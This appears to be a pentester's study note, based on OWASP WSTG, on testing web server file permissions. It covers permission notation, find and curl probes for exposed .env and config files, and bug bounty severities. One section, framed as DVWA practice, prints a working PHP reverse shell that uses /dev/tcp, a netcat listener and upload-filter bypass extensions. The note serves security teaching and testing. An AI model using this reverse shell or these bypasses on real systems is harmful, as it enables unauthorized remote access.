## 🎯 What This Test Is For

Every file on a server has permissions — who can read, write, or execute it. If set incorrectly — wrong people access sensitive files like configs, logs, keys, and credentials.

> 💡 Think of it like a house — some rooms should be locked. Wrong permissions = unlocked safe accessible to everyone.

---

## 🔥 Files That Need Correct Permissions

|File Type|Risk if Wrong Permissions|
|---|---|
|Config files|DB credentials, API keys exposed|
|Log files|User activity, session IDs leaked|
|Upload directory|Attacker uploads & executes files|
|Executable scripts|Unauthorized code execution|
|Database files|Direct data access|
|Temp files|Sensitive data leakage|
|Encryption keys|Full encryption bypass|

---

## 📖 Reading Linux Permissions

```
-rw-r--r--  config.php
 │││ │││ └── Others: read only
 │││ └──── Group: read only
 └──── Owner: read + write
```

|Permission|Meaning|
|---|---|
|`r`|Read|
|`w`|Write|
|`x`|Execute|
|`-`|No access|

**Dangerous permissions:**

```bash
-rwxrwxrwx   ← everyone read/write/execute = critical
-rw-rw-rw-   ← everyone read/write = dangerous
777           ← same as rwxrwxrwx in numeric
```

**Safe permissions:**

```bash
-rw-------   ← owner only = good for sensitive files
-rw-r-----   ← owner writes, group reads = acceptable
600 or 640   ← numeric equivalents
```

---

## 🛠️ Testing WITH Shell Access (CTF/Internal Pentest)

```bash
# Check single file permissions
ls -la /var/www/html/config.php

# Check directory recursively
namei -l /var/www/html/

# Find world-writable files (dangerous)
find /var/www -perm -o+w -type f

# Find world-readable sensitive files
find /var/www -name "*.env" -o -name "*.config" | xargs ls -la

# Find executable files by everyone
find /var/www -perm -o+x -type f
```

---

## 🌐 Testing WITHOUT Shell Access (Bug Bounty/Black Box)

### 1️⃣ Try Accessing Sensitive Files Directly

```bash
curl http://target.com/.env
curl http://target.com/config.php
curl http://target.com/config/database.yml
curl http://target.com/logs/error.log
```

> If returns content instead of 403 → permissions too loose → finding

### 2️⃣ Check Upload Directory Execution

```bash
# Upload a PHP file → try executing it
curl http://target.com/uploads/test.php
# If executes → dangerous permission misconfiguration
```

### 3️⃣ Check Directory Listing

```bash
curl http://target.com/logs/
curl http://target.com/uploads/
curl http://target.com/config/
# If shows file list → world-readable directory → finding
```

---

## 📋 When Does This Test Apply?

|Scenario|How You Test|
|---|---|
|Bug bounty / black box|Indirect — try accessing files via web|
|CTF / post-exploitation|Direct — `ls -la`, `namei`, `find`|
|Internal pentest|Both methods|

---

## 🐚 Reverse Shell via File Upload (DVWA Practice)

If upload vulnerability found → upload PHP reverse shell:

```php
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/YOUR_IP/9000 0>&1'");
?>
```

```bash
# Start listener first
nc -lvnp 9000

# Visit uploaded file
http://target.com/hackable/uploads/shell.php
```

**If .php blocked — try bypass extensions:**

```
shell.php5
shell.phtml
shell.pHp
shell.php.jpg
```

---

## 💡 Bug Bounty Relevance

|Finding|Severity|
|---|---|
|Config file with DB credentials world-readable|🔴 Critical|
|Upload directory allows PHP execution|🔴 Critical|
|`.env` file publicly accessible|🔴 Critical|
|Log files accessible via web|🟠 High|
|Directory listing on sensitive folders|🟠 Medium-High|

---

_Source: OWASP WSTG v4.2 — Section 4.2.9_